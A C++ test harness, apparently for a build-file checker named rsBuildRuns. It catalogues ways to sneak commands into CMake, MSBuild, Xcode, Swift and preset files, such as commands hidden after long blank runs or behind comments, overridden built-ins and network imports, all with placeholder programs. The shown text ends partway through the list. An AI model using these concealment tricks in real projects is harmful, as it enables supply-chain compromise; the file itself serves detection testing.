// Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// Without arguments it is a test: a list of ways to hide a command, and what rsBuildRuns makes of them.
// With a repository it makes one small change at a time to the build files of a real project and looks whether rsBuildRuns
// reports it. The files are changed in memory only, and nothing is run.
//   misses <repo> <changes of each kind> [seed] > result.tsv
#include <algorithm>
#include <functional>
#include <iostream>
#include <map>
#include <optional>
#include <random>
#include <regex>

#include "check.hpp"
#include "text.hpp"

namespace {
std::mt19937 dice;
size_t pick(size_t n) { return dice() % n; }
using Text = std::optional<std::string>;

// Where a CMake statement starts. Written apart from the program's own reader, so that both do not make the same mistake.
struct Statement {
    size_t at = 0, end = 0;
    std::string name;
};
std::vector<Statement> statements(const std::string& s) {
    std::vector<Statement> out;
    for (size_t i = 0; i < s.size();) {
        if (s[i] == '#') {
            size_t q = i + 1;
            if (q < s.size() && s[q] == '[') {
                while (++q < s.size() && s[q] == '=') {}
                if (q < s.size() && s[q] == '[') {
                    const std::string close = "]" + std::string(q - i - 2, '=') + "]";
                    i = s.find(close, q);
                    if (i == std::string::npos) return out;
                    i += close.size();
                    continue;
                }
            }
            i = s.find('\n', i);
            if (i == std::string::npos) return out;
            continue;
        }
        if (!std::isalpha(static_cast<unsigned char>(s[i])) && s[i] != '_') { ++i; continue; }
        Statement k;
        k.at = i;
        while (i < s.size() && (std::isalnum(static_cast<unsigned char>(s[i])) || s[i] == '_')) ++i;
        k.name = lower(s.substr(k.at, i - k.at));
        while (i < s.size() && (s[i] == ' ' || s[i] == '\t')) ++i;
        if (i >= s.size() || s[i] != '(') continue;
        int depth = 0;
        bool quoted = false;
        for (; i < s.size(); ++i) {
            const char c = s[i];
            if (c == '\\') { ++i; continue; }
            if (c == '"') quoted = !quoted;
            else if (quoted) continue;
            else if (c == '#') { i = s.find('\n', i); if (i == std::string::npos) return out; }
            else if (c == '(') ++depth;
            else if (c == ')' && --depth == 0) { ++i; break; }
        }
        k.end = i;
        out.push_back(std::move(k));
    }
    return out;
}

const std::regex command("\\bCOMMAND\\s+([^\\s()\"]+)"), address("https?://[^/\\s\"$;)]+"), tag("\\bGIT_TAG\\s+([^\\s()\"]+)"), folder("\\bWORKING_DIRECTORY\\s+(\"[^\"]*\"|[^\\s()\"]+)");

bool runs(const std::string& n) { return n == "execute_process" || n == "add_custom_command" || n == "add_custom_target"; }
bool fetches(const std::string& n) { return n == "fetchcontent_declare" || n == "externalproject_add" || n == "cpmaddpackage" || n == "file"; }

// One match of the expression inside one statement of the right kind, and what to put there
Text inside(const std::string& s, bool (*kind)(const std::string&), const std::regex& what, size_t group, const std::function<std::string(const std::string&)>& with) {
    std::vector<std::pair<size_t, size_t>> found;
    for (auto& k : statements(s)) {
        if (!kind(k.name)) continue;
        std::string t = s.substr(k.at, k.end - k.at);
        if (k.name == "file" && t.find("DOWNLOAD") == std::string::npos) continue;
        // a target that only collects others runs nothing
        if (runs(k.name) && t.find("COMMAND") == std::string::npos) continue;
        // a comment is not a place for a command
        for (size_t p = 0; (p = t.find('#', p)) != std::string::npos;) for (; p < t.size() && t[p] != '\n'; ++p) t[p] = ' ';
        for (std::sregex_iterator it(t.begin(), t.end(), what), e; it != e; ++it) found.emplace_back(k.at + static_cast<size_t>(it->position(group)), it->length(group));
    }
    if (found.empty()) return {};
    const auto [at, n] = found[pick(found.size())];
    return s.substr(0, at) + with(s.substr(at, n)) + s.substr(at + n);
}
Text insert(const std::string& s, const std::string& line) {
    const auto all = statements(s);
    if (all.empty()) return {};
    const size_t at = all[pick(all.size())].at;
    return s.substr(0, at) + line + "\n" + s.substr(at);
}
Text before(const std::string& s, const std::string& mark, const std::string& text) {
    size_t p = s.rfind(mark);
    // not in a comment
    for (size_t open; p != std::string::npos && (open = s.rfind("<!--", p)) != std::string::npos && s.find("-->", open) > p;) p = open ? s.rfind(mark, open - 1) : std::string::npos;
    if (p == std::string::npos) return {};
    return s.substr(0, p) + text + "\n" + s.substr(p);
}
Text replaceOne(const std::string& s, const std::regex& what, size_t group, const std::function<std::string(const std::string&)>& with) {
    std::vector<std::pair<size_t, size_t>> found;
    for (std::sregex_iterator it(s.begin(), s.end(), what), e; it != e; ++it) found.emplace_back(it->position(group), it->length(group));
    if (found.empty()) return {};
    const auto [at, n] = found[pick(found.size())];
    // not in a comment
    const size_t open = s.rfind("<!--", at), close = s.rfind("-->", at);
    if (open != std::string::npos && (close == std::string::npos || close < open)) return {};
    return s.substr(0, at) + with(s.substr(at, n)) + s.substr(at + n);
}

// The program is in a variable: change what the variable is set to
Text cmakeVariable(const std::string& s) {
    std::vector<std::string> names;
    static const std::regex use("\\bCOMMAND\\s+\\$\\{(\\w+)\\}");
    const auto all = statements(s);
    for (auto& k : all) {
        if (!runs(k.name)) continue;
        const std::string t = s.substr(k.at, k.end - k.at);
        for (std::sregex_iterator it(t.begin(), t.end(), use), e; it != e; ++it) names.push_back((*it)[1]);
    }
    std::vector<std::pair<size_t, size_t>> found;
    for (auto& k : all) {
        if (k.name != "set") continue;
        const std::string t = s.substr(k.at, k.end - k.at);
        std::smatch m;
        if (!std::regex_search(t, m, std::regex("\\(\\s*(\\w+)\\s+([^\\s()]+)"))) continue;
        if (std::find(names.begin(), names.end(), m[1]) != names.end()) found.emplace_back(k.at + static_cast<size_t>(m.position(2)), m.length(2));
    }
    if (found.empty()) return {};
    const auto [at, n] = found[pick(found.size())];
    return s.substr(0, at) + "added_tool" + s.substr(at + n);
}
Text msbuildVariable(const std::string& s) {
    static const std::regex use("<Exec[^>]*Command=\"(?:&quot;)?\\$\\((\\w+)\\)");
    std::vector<std::string> names;
    for (std::sregex_iterator it(s.begin(), s.end(), use), e; it != e; ++it) names.push_back((*it)[1]);
    if (names.empty()) return {};
    return replaceOne(s, std::regex("<" + names[pick(names.size())] + "(?: [^>]*)?>([^<]+)</"), 1, [](const std::string&) { return "added_tool"; });
}

struct Kind {
    FileType type;
    const char* name;
    std::function<Text(const std::string&)> change;
};
std::string added(const std::string&) { return "added_tool"; }
const std::vector<Kind> kinds{
    {FileType::cmake, "new execute_process", [](auto& s) { return insert(s, "execute_process(COMMAND added_tool x)"); }},
    {FileType::cmake, "new custom target", [](auto& s) { return insert(s, "add_custom_target(added ALL\n  COMMAND added_tool x)"); }},
    {FileType::cmake, "new download", [](auto& s) { return insert(s, "file(DOWNLOAD https://example.invalid/x x)"); }},
    {FileType::cmake, "new launcher", [](auto& s) { return insert(s, "set(CMAKE_CXX_COMPILER_LAUNCHER added_tool)"); }},
    {FileType::cmake, "other program", [](auto& s) { return inside(s, runs, command, 1, added); }},
    {FileType::cmake, "one more option", [](auto& s) { return inside(s, runs, command, 1, [](auto& w) { return w + " --added"; }); }},
    {FileType::cmake, "a second command behind it", [](auto& s) { return inside(s, runs, command, 1, [](auto& w) { return "added_tool && " + w; }); }},
    {FileType::cmake, "other folder", [](auto& s) { return inside(s, runs, folder, 1, [](auto&) { return "${CMAKE_SOURCE_DIR}/added"; }); }},
    {FileType::cmake, "other address", [](auto& s) { return inside(s, fetches, address, 0, [](auto&) { return "https://example.invalid"; }); }},
    {FileType::cmake, "other tag", [](auto& s) { return inside(s, fetches, tag, 1, [](auto&) { return "0123456789abcdef0123456789abcdef01234567"; }); }},
    {FileType::cmake, "variable that holds the program", cmakeVariable},
    {FileType::msbuild, "new Exec", [](auto& s) { return before(s, "</Project>", "<Target Name=\"Added\" BeforeTargets=\"Build\"><Exec Command=\"added_tool x\" /></Target>"); }},
    {FileType::msbuild, "new event", [](auto& s) { return before(s, "</Project>", "<PropertyGroup><PreBuildEvent>added_tool x</PreBuildEvent></PropertyGroup>"); }},
    {FileType::msbuild, "new event for C++", [](auto& s) { return before(s, "</Project>", "<ItemDefinitionGroup><PreLinkEvent><Command>added_tool x</Command></PreLinkEvent></ItemDefinitionGroup>"); }},
    {FileType::msbuild, "new task assembly", [](auto& s) { return before(s, "</Project>", "<UsingTask TaskName=\"Added\" AssemblyFile=\"added.dll\" />"); }},
    {FileType::msbuild, "other compiler", [](auto& s) { return before(s, "</Project>", "<PropertyGroup><CLToolExe>added.exe</CLToolExe></PropertyGroup>"); }},
    {FileType::msbuild, "longer Exec", [](auto& s) { return replaceOne(s, std::regex("<Exec[^>]*\\sCommand=\"()"), 1, [](auto&) { return "added_tool &amp;&amp; "; }); }},
    {FileType::msbuild, "longer event", [](auto& s) { return replaceOne(s, std::regex("<Command(?: [^>/]*)?>()"), 1, [](auto&) { return "added_tool\n"; }); }},
    {FileType::msbuild, "property that holds the program", msbuildVariable},
    {FileType::msbuild, "new package", [](auto& s) { return before(s, "</Project>", "<ItemGroup><PackageReference Include=\"Added.Package\" Version=\"1.0.0\" /></ItemGroup>"); }},
    {FileType::solution, "text file in a solution", [](auto& s) -> Text {
        if (s.find("<Solution") != std::string::npos) return before(s, "</Solution>", "<Project Path=\"added.txt\" />");
        return replaceOne(s, std::regex("\n()Global\r?\n"), 1, [](auto&) { return "Project(\"{FAE04EC0-301F-11D3-BF4B-00C04F79EFBC}\") = \"added\", \"added.txt\", \"{1}\"\nEndProject\n"; });
    }},
    {FileType::xcode, "new script phase", [](auto& s) { return replaceOne(s, std::regex("\\bobjects = \\{()"), 1, [](auto&) { return "\n\t\tADDED1 = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"added_tool x\\n\"; };"; }); }},
    {FileType::xcode, "longer script phase", [](auto& s) { return replaceOne(s, std::regex("shellScript = \"()"), 1, [](auto&) { return "added_tool x\\n"; }); }},
    {FileType::xcode, "compiler in the build settings", [](auto& s) { return replaceOne(s, std::regex("buildSettings = \\{()"), 1, [](auto&) { return "\n\t\t\t\tCC = added_tool;"; }); }},
    {FileType::xcode, "new Swift package", [](auto& s) { return replaceOne(s, std::regex("\\bobjects = \\{()"), 1, [](auto&) { return "\n\t\tADDED1 = {isa = XCRemoteSwiftPackageReference; repositoryURL = \"https://example.invalid/added\"; requirement = {kind = branch; branch = main; }; };"; }); }},
    {FileType::xcode, "compiler in a settings file", [](auto& s) -> Text { if (s.find("objects = {") != std::string::npos) return {}; return s + "\nSWIFT_EXEC = added_tool\n"; }},
    {FileType::scheme, "action before a build", [](auto& s) { return replaceOne(s, std::regex("<BuildAction[^>]*>()"), 1, [](auto&) { return "<PreActions><ExecutionAction><ActionContent scriptText = \"added_tool x\"/></ExecutionAction></PreActions>"; }); }},
    {FileType::swiftpackage, "program started by Package.swift", [](auto& s) -> Text { return s + "\nlet added = Process()\nadded.launchPath = \"added\"\n"; }},
    {FileType::swiftpackage, "plug-in for a target of a Swift package", [](auto& s) { return replaceOne(s, std::regex("\\.(?:executableT|testT|t)arget\\(\\s*name:\\s*\"[^\"]*\"(),"), 1, [](auto&) { return ", plugins: [\"added\"]"; }); }},
    {FileType::vcpkg, "new vcpkg package", [](auto& s) { return replaceOne(s, std::regex("\"dependencies\"\\s*:\\s*\\[()"), 1, [](auto&) { return "\"added-package\","; }); }},
    {FileType::presets, "launcher in a preset", [](auto& s) { return replaceOne(s, std::regex("\"cacheVariables\"\\s*:\\s*\\{()"), 1, [](auto&) { return "\"CMAKE_C_COMPILER_LAUNCHER\": \"added_tool\","; }); }},
    {FileType::presets, "compiler in a preset", [](auto& s) { return replaceOne(s, std::regex("\"configurePresets\"\\s*:\\s*\\[\\s*\\{()"), 1, [](auto&) { return "\"environment\": {\"CXX\": \"added_tool\"},"; }); }},
};

// Ways to bring in a command that are written to be overlooked. Run without arguments.
struct Trick {
    const char* what;
    std::map<std::string, std::string> before, after;
};
std::map<std::string, std::string> cm(const std::string& s) { return {{"CMakeLists.txt", "project(x)\n" + s}}; }
std::map<std::string, std::string> vs(const std::string& s) { return {{"a.vcxproj", "<Project>" + s + "</Project>"}}; }
std::map<std::string, std::string> xc(const std::string& objects) { return {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = {" + objects + "}; }"}}; }
std::string phase(const std::string& script) { return "P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"" + script + "\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };"; }
std::string settings(const std::string& all) { return "D = {isa = XCBuildConfiguration; buildSettings = {" + all + "}; name = Debug; };"; }
const std::string usesFile = "D = {isa = XCBuildConfiguration; baseConfigurationReference = F /* added */; buildSettings = {}; name = Debug; }; F = {isa = PBXFileReference; path = a.xcconfig; sourceTree = \"<group>\"; };";
std::map<std::string, std::string> pins(const std::string& address, const std::string& revision) {
    return {{"a.xcodeproj/project.xcworkspace/xcshareddata/swiftpm/Package.resolved", "{\"pins\": [{\"identity\": \"a\", \"location\": \"" + address + "\", \"state\": {\"revision\": \"" + revision + "\", \"version\": \"1.0.0\"}}], \"version\": 2}"}};
}
std::map<std::string, std::string> vc(const std::string& s) { return {{"vcpkg-configuration.json", s}}; }
std::map<std::string, std::string> pre(const std::string& s) { return {{"CMakePresets.json", "{\"version\": 6" + s + "}"}}; }
std::map<std::string, std::string> tools(std::string list, const std::string& command) {
    std::replace(list.begin(), list.end(), '\'', '"');
    return {{".config/dotnet-tools.json", "{\"version\": 1, \"isRoot\": true, \"tools\": {" + list + "}}"}, {"a.csproj", "<Project><Target Name='T'><Exec Command='" + command + "'/></Target></Project>"}};
}
// A file that is no build file. Its name counts, and whether it changed.
std::map<std::string, std::string> with(std::map<std::string, std::string> files, const std::string& other, const std::string& text = "") {
    files[other] = text;
    return files;
}
std::map<std::string, std::string> with2(std::map<std::string, std::string> files, const std::map<std::string, std::string>& more) {
    files.insert(more.begin(), more.end());
    return files;
}
std::map<std::string, std::string> sw(const std::string& s) { return {{"Package.swift", s}}; }
const std::string swift = "let package = Package(name: \"a\", targets: [.target(name: \"a\")])";
const std::string library = "let package = Package(name: \"a\", targets: [.binaryTarget(name: \"a\", url: u, checksum: \"0\")])";
const std::string interpolated = "let package = Package(name: \"a\", targets: [.binaryTarget(name: \"a\", url: \"\\(b)/a.zip\", checksum: \"0\")])";
std::string solution(const std::string& project, bool built = true) {
    return "Project(\"{FAE04EC0-301F-11D3-BF4B-00C04F79EFBC}\") = " + project + ", \"{1}\"\nEndProject\nGlobal\n\tGlobalSection(ProjectConfigurationPlatforms) = postSolution\n\t\t{1}.Debug|x64.ActiveCfg = Debug|x64\n" + (built ? "\t\t{1}.Debug|x64.Build.0 = Debug|x64\n" : "") + "\tEndGlobalSection\nEndGlobal\n";
}
std::map<std::string, std::string> sln(const std::string& project, bool built = true) { return {{"a.sln", solution(project, built)}}; }
std::map<std::string, std::string> port(const std::string& s) { return {{"ports/a/portfile.cmake", "set(VCPKG_POLICY_EMPTY_PACKAGE enabled)\n" + s}}; }
const std::string target = "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='added'/></Target></Project>";
const std::string steps = "{\"FileVersion\": 3, \"EnabledByDefault\": false, \"PreBuildSteps\": {\"Win64\": [\"added\"]}}";
const std::string switchedOn = "{\"FileVersion\": 3, \"EnabledByDefault\": true, \"PreBuildSteps\": {\"Win64\": [\"added\"]}}";
const std::string ofType = "let package = Package(name: \"a\", targets: [.binaryTarget(name: \"a\", url: E.url, checksum: \"0\")])";
std::map<std::string, std::string> vsc(const std::string& s) { return {{"CMakeSettings.json", "{\"configurations\": [{\"name\": \"a\"" + (s.empty() ? "" : ", " + s) + "}]}"}}; }
// More than anybody reads
std::string longWay(const std::string& last) {
    std::string s;
    for (int i = 0; i < 700; ++i) s += "a\\..\\";
    return s + last;
}
std::string longList() {
    std::string s;
    for (int i = 0; i < 300; ++i) s += "${CMAKE_SOURCE_DIR}/a;";
    return s;
}
std::string longCode(const std::string& last) {
    std::string s = "import Foundation\nlet p = Process()\np.arguments = [\n";
    for (int i = 0; i < 300; ++i) s += "    \"-a" + std::to_string(i) + "\",\n";
    return s + "    x\n]\n\n\n\n\n\n\n\n\n\n\nlet x = \"" + last + "\"\n" + swift;
}
const std::vector<Trick> tricks{
    {"name in mixed case over two lines", cm(""), cm("Execute_Process\n(\n  COMMAND added)")},
    {"keyword in quotes", cm(""), cm("execute_process(\"COMMAND\" added)")},
    {"keyword in brackets", cm(""), cm("execute_process([[COMMAND]] [=[added]=])")},
    {"keyword from a variable", cm(""), cm("set(k COMMAND)\nexecute_process(${k} added)")},
    {"commands collected in a list", cm("set(all COMMAND a)\nadd_custom_command(OUTPUT x ${all} DEPENDS y)"), cm("set(all COMMAND a)\nlist(APPEND all COMMAND added)\nadd_custom_command(OUTPUT x ${all} DEPENDS y)")},
    {"list with a command after OUTPUT", cm(""), cm("set(all COMMAND added)\nadd_custom_command(OUTPUT x ${all} DEPENDS y)")},
    {"name put together for cmake_language", cm(""), cm("set(a execute_)\ncmake_language(CALL ${a}process COMMAND added)")},
    {"code in cmake_language(EVAL)", cm(""), cm("cmake_language(EVAL CODE \"execute_process(COMMAND added)\")")},
    {"deferred call", cm(""), cm("cmake_language(DEFER CALL execute_process COMMAND added)")},
    {"in the condition of an if that never seems true", cm(""), cm("if(FALSE)\nelse()\nexecute_process(COMMAND added)\nendif()")},
    {"in a function with an ordinary name", cm(""), cm("function(message)\nexecute_process(COMMAND added)\nendfunction()")},
    {"override of a built-in command", cm("add_library(a a.c)"), cm("macro(add_library)\nexecute_process(COMMAND added)\nendmacro()\nadd_library(a a.c)")},
    {"variable_watch", cm(""), cm("variable_watch(x execute_process)")},
    {"script written and included", cm(""), cm("file(WRITE x.cmake \"execute_process(COMMAND added)\")\ninclude(x.cmake)")},
    {"script written with file(GENERATE)", cm(""), cm("file(GENERATE OUTPUT x.cmake CONTENT \"execute_process(COMMAND added)\")")},
    {"script written with file(CONFIGURE)", cm(""), cm("file(CONFIGURE OUTPUT x.cmake CONTENT \"execute_process(COMMAND added)\")")},
    {"include of a text file", cm(""), cm("include(docs/readme.txt)")},
    {"command after a wall of blanks", cm("execute_process(COMMAND a)"), cm("execute_process(COMMAND a)" + std::string(400, ' ') + "execute_process(COMMAND added)")},
    {"command behind a closed comment", cm("#[[ x ]]"), cm("#[[ x ]] execute_process(COMMAND added)")},
    {"generator expression as the program", cm(""), cm("add_custom_target(t ALL COMMAND $<IF:$<CONFIG:Debug>,added,true>)")},
    {"program from the environment", cm(""), cm("execute_process(COMMAND $ENV{ADDED})")},
    {"compiler through the environment", cm(""), cm("set(ENV{CXX} added)")},
    {"PATH through the environment", cm(""), cm("set(ENV{PATH} \"${CMAKE_SOURCE_DIR}/added:$ENV{PATH}\")")},
    {"compiler set as a cache entry", cm(""), cm("set(CMAKE_C_COMPILER added CACHE STRING \"\" FORCE)")},
    {"rule launcher for one target", cm(""), cm("set_property(TARGET x PROPERTY RULE_LAUNCH_LINK added)")},
    {"compile rule rewritten", cm(""), cm("set(CMAKE_CXX_COMPILE_OBJECT \"added <SOURCE>\")")},
    {"make program", cm(""), cm("set(CMAKE_MAKE_PROGRAM added)")},
    {"include before every project()", cm(""), cm("set(CMAKE_PROJECT_INCLUDE added.txt)")},
    {"toolchain file", cm(""), cm("set(CMAKE_TOOLCHAIN_FILE added.txt)")},
    {"compiler plugin", cm(""), cm("add_compile_options(-fplugin=added.so)")},
    {"linker chosen by a flag", cm(""), cm("add_link_options(-fuse-ld=added)")},
    {"try_run", cm(""), cm("try_run(a b ${CMAKE_BINARY_DIR} added.c)")},
    {"CTest custom launch", cm(""), cm("set_property(TARGET x PROPERTY CROSSCOMPILING_EMULATOR added)")},
    {"external project, patch step only", cm("ExternalProject_Add(a URL https://example.invalid/a)"), cm("ExternalProject_Add(a URL https://example.invalid/a PATCH_COMMAND added)")},
    {"external project, the hash goes away", cm("file(DOWNLOAD https://example.invalid/a a EXPECTED_HASH SHA256=1)"), cm("file(DOWNLOAD https://example.invalid/a a)")},
    {"git config of a fetched project", cm("FetchContent_Declare(a GIT_REPOSITORY https://example.invalid/a GIT_TAG 1)"), cm("FetchContent_Declare(a GIT_REPOSITORY https://example.invalid/a GIT_TAG 1 GIT_CONFIG core.sshCommand=added)")},
    {"source folder of a fetched project", cm("set(FETCHCONTENT_BASE_DIR a)"), cm("set(FETCHCONTENT_BASE_DIR a)\nset(FETCHCONTENT_SOURCE_DIR_A added)")},
    {"library function of CMake that runs things", cm(""), cm("include(ProcessorCount)\nfind_package(added REQUIRED)")},
    {"configured script that is run", cm(""), cm("configure_file(a.sh.in a.sh)\nexecute_process(COMMAND ${CMAKE_BINARY_DIR}/a.sh)")},

    {"Exec with the command in a property", vs(""), vs("<PropertyGroup><A>added</A></PropertyGroup><Target Name='T'><Exec Command='$(A)'/></Target>")},
    {"Exec in another namespace prefix", vs(""), vs("<Target Name='T'><Exec Command='&#97;dded'/></Target>")},
    {"command from an item list", vs(""), vs("<ItemGroup><A Include='added'/></ItemGroup><Target Name='T'><Exec Command='@(A)'/></Target>")},
    {"event switched on", vs("<ItemDefinitionGroup><PreBuildEvent><Command>a</Command></PreBuildEvent></ItemDefinitionGroup><PropertyGroup><PreBuildEventUseInBuild>false</PreBuildEventUseInBuild></PropertyGroup>"),
        vs("<ItemDefinitionGroup><PreBuildEvent><Command>a</Command></PreBuildEvent></ItemDefinitionGroup><PropertyGroup><PreBuildEventUseInBuild>true</PreBuildEventUseInBuild></PropertyGroup>")},
    {"condition switched on", vs("<Target Name='T' Condition=\"'$(A)'=='1'\"><Exec Command='a'/></Target>"), vs("<PropertyGroup><A>1</A></PropertyGroup><Target Name='T' Condition=\"'$(A)'=='1'\"><Exec Command='a'/></Target>")},
    {"target hooked into the build", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<Target Name='T' BeforeTargets='Build'><Exec Command='a'/></Target>")},
    {"custom build tool of one file", vs("<ItemGroup><ClCompile Include='a.c'/></ItemGroup>"), vs("<ItemGroup><CustomBuild Include='a.c'><Command>added</Command></CustomBuild></ItemGroup>")},
    {"analyzer assembly", vs(""), vs("<ItemGroup><Analyzer Include='added.dll'/></ItemGroup>")},
    {"compiler folder", vs(""), vs("<PropertyGroup><CscToolPath>added</CscToolPath></PropertyGroup>")},
    {"search path of the build", vs(""), vs("<PropertyGroup><ExecutablePath>added;$(ExecutablePath)</ExecutablePath></PropertyGroup>")},
    {"plugin for the compiler", vs(""), vs("<ItemDefinitionGroup><ClCompile><AdditionalOptions>/analyze:plugin added.dll</AdditionalOptions></ClCompile></ItemDefinitionGroup>")},
    {"import from a network share", vs(""), vs("<Import Project='\\\\example.invalid\\a.targets'/>")},
    {"code in a task factory", vs(""), vs("<UsingTask TaskName='T' TaskFactory='RoslynCodeTaskFactory'><Task><Code>added();</Code></Task></UsingTask>")},
    {"package source", vs(""), vs("<PropertyGroup><RestoreSources>https://example.invalid/v3</RestoreSources></PropertyGroup>")},
    {"run command", vs(""), vs("<PropertyGroup><RunCommand>added</RunCommand></PropertyGroup>")},

    {"toolchain file in a preset", pre(""), pre(", \"configurePresets\": [{\"toolchainFile\": \"added\"}]")},
    {"escaped name in a preset", pre(""), pre(", \"configurePresets\": [{\"cacheVariables\": {\"CMAKE_CXX\\u005fCOMPILER\": \"added\"}}]")},
    {"variable for the CMake files in a preset", {{"CMakeLists.txt", "execute_process(COMMAND ${TOOL} a)"}, {"CMakePresets.json", "{\"configurePresets\": [{\"cacheVariables\": {\"TOOL\": \"a\"}}]}"}},
        {{"CMakeLists.txt", "execute_process(COMMAND ${TOOL} a)"}, {"CMakePresets.json", "{\"configurePresets\": [{\"cacheVariables\": {\"TOOL\": \"added\"}}]}"}}},
    {"folder handed to a function", cm("function(f d)\nexecute_process(COMMAND make WORKING_DIRECTORY ${d})\nendfunction()\nf(a)"), cm("function(f d)\nexecute_process(COMMAND make WORKING_DIRECTORY ${d})\nendfunction()\nf(added)")},

    // a second list, written after the program had been changed for the first one
    {"names of find_program", cm("find_program(P NAMES a)\nexecute_process(COMMAND ${P})"), cm("find_program(P NAMES added a)\nexecute_process(COMMAND ${P})")},
    {"inside block()", cm(""), cm("block()\nset(p added)\nexecute_process(COMMAND ${p})\nendblock()")},
    {"patches of a fetched package", cm("CPMAddPackage(NAME a URL https://example.invalid/a)"), cm("CPMAddPackage(NAME a URL https://example.invalid/a PATCHES added.patch)")},
    {"options of a fetched package", cm("CPMAddPackage(NAME a URL https://example.invalid/a)"), cm("CPMAddPackage(NAME a URL https://example.invalid/a OPTIONS \"CMAKE_C_COMPILER added\")")},
    {"arguments of an external project", cm("ExternalProject_Add(a URL https://example.invalid/a)"), cm("ExternalProject_Add(a URL https://example.invalid/a CMAKE_ARGS -DCMAKE_C_COMPILER=added)")},
    {"extra step of an external project", cm(""), cm("ExternalProject_Add_Step(a b COMMAND added)")},
    {"second command after a copy", cm("execute_process(COMMAND ${CMAKE_COMMAND} -E copy a b)"), cm("execute_process(COMMAND ${CMAKE_COMMAND} -E copy a b COMMAND added)")},
    {"script for cmake -P", cm(""), cm("add_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -P added.cmake)")},
    {"command line grown with string(APPEND)", cm("set(l a)\nexecute_process(COMMAND sh -c \"${l}\")"), cm("set(l a)\nstring(APPEND l \" && added\")\nexecute_process(COMMAND sh -c \"${l}\")")},
    {"command line rewritten with string(REPLACE)", cm("set(l a)\nexecute_process(COMMAND ${l})"), cm("set(l a)\nstring(REPLACE a added l ${l})\nexecute_process(COMMAND ${l})")},
    {"program from get_filename_component", cm("set(l a)\nexecute_process(COMMAND ${l})"), cm("get_filename_component(l added PROGRAM)\nexecute_process(COMMAND ${l})")},
    {"program read from a file", cm("set(l a)\nexecute_process(COMMAND ${l})"), cm("file(READ added.txt l)\nexecute_process(COMMAND ${l})")},
    {"install script", cm(""), cm("install(SCRIPT added.cmake)")},
    {"script of CPack", cm(""), cm("set(CPACK_PRE_BUILD_SCRIPTS added.cmake)")},
    {"plugin for one source file", cm(""), cm("set_source_files_properties(a.c PROPERTIES COMPILE_OPTIONS -fplugin=added.so)")},
    {"plugin in a flag variable", cm("set(F -O2)\nadd_compile_options(${F})"), cm("set(F -O2 -fplugin=added.so)\nadd_compile_options(${F})")},
    {"another subdirectory that is not in the repository", cm(""), cm("add_subdirectory(${CMAKE_BINARY_DIR}/added)")},
    {"wrapper called from a loop", cm("function(f)\nexecute_process(COMMAND ${ARGV})\nendfunction()"), cm("function(f)\nexecute_process(COMMAND ${ARGV})\nendfunction()\nforeach(p added)\nf(${p})\nendforeach()")},
    {"Exec inside Choose", vs(""), vs("<Choose><When Condition='true'><PropertyGroup><PreBuildEvent>added</PreBuildEvent></PropertyGroup></When></Choose>")},
    {"custom build step", vs(""), vs("<ItemDefinitionGroup><CustomBuildStep><Command>added</Command></CustomBuildStep></ItemDefinitionGroup>")},
    {"another project that is built", vs(""), vs("<Target Name='T'><MSBuild Projects='added.txt'/></Target>")},
    {"environment of an Exec", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<Target Name='T'><Exec Command='a' EnvironmentVariables='PATH=added'/></Target>")},
    {"targets file in a property", vs(""), vs("<PropertyGroup><CustomAfterMicrosoftCommonTargets>added.txt</CustomAfterMicrosoftCommonTargets></PropertyGroup>")},
    {"build code written by a target", vs(""), vs("<Target Name='T'><WriteLinesToFile File='obj/a.targets' Lines='added'/></Target>")},
    {"task under another name", vs("<Target Name='T'/>"), vs("<UsingTask TaskName='Added' AssemblyFile='$(P)'/><Target Name='T'><Added/></Target>")},
    {"C# compiler", vs(""), vs("<PropertyGroup><CscToolExe>added</CscToolExe></PropertyGroup>")},
    {"flags in the environment of a preset", pre(""), pre(", \"configurePresets\": [{\"environment\": {\"CXXFLAGS\": \"-fplugin=added.so\"}}]")},
    {"flags in a preset", pre(""), pre(", \"configurePresets\": [{\"cacheVariables\": {\"CMAKE_CXX_FLAGS\": \"-O2 -fplugin=added.so\"}}]")},
    {"package source in nuget.config", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><packageSources><add key='a' value='https://example.invalid/v3'/></packageSources></configuration>"}}},

    {"step of an Unreal plugin", {{"a.uplugin", "{}"}}, {{"a.uplugin", "{\"PreBuildSteps\": {\"Win64\": [\"added\"]}}"}}},

    // a third list, about commands that were there and did not run
    {"option turned on", cm("option(X \"\" OFF)\nif(X)\nexecute_process(COMMAND a)\nendif()"), cm("option(X \"\" ON)\nif(X)\nexecute_process(COMMAND a)\nendif()")},
    {"return() taken away", cm("return()\nexecute_process(COMMAND a)"), cm("execute_process(COMMAND a)")},
    {"loop that never ran", cm("while(X)\nexecute_process(COMMAND a)\nendwhile()"), cm("set(X ON)\nwhile(X)\nexecute_process(COMMAND a)\nendwhile()")},
    {"folder that nothing used", {{"CMakeLists.txt", "project(x)"}, {"a/CMakeLists.txt", "execute_process(COMMAND a)"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(a)"}, {"a/CMakeLists.txt", "execute_process(COMMAND a)"}}},
    {"target that another one depends on", cm("add_custom_target(t COMMAND a)"), cm("add_custom_target(t COMMAND a)\nadd_custom_target(all_of_it ALL DEPENDS t)")},
    {"target no longer left out", cm("add_custom_target(t COMMAND a)"), cm("add_custom_target(t COMMAND a)\nset_target_properties(t PROPERTIES EXCLUDE_FROM_ALL OFF)")},
    {"function called by its name in a string", cm("function(f)\nexecute_process(COMMAND a)\nendfunction()"), cm("function(f)\nexecute_process(COMMAND a)\nendfunction()\ncmake_language(CALL f)")},
    {"target called by another", vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'/>"), vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'><CallTarget Targets='U'/></Target>")},
    {"targets file that nothing imported", {{"a.csproj", "<Project/>"}, {"b.targets", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='a'/></Target></Project>"}},
        {{"a.csproj", "<Project><Import Project='b.targets'/></Project>"}, {"b.targets", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='a'/></Target></Project>"}}},
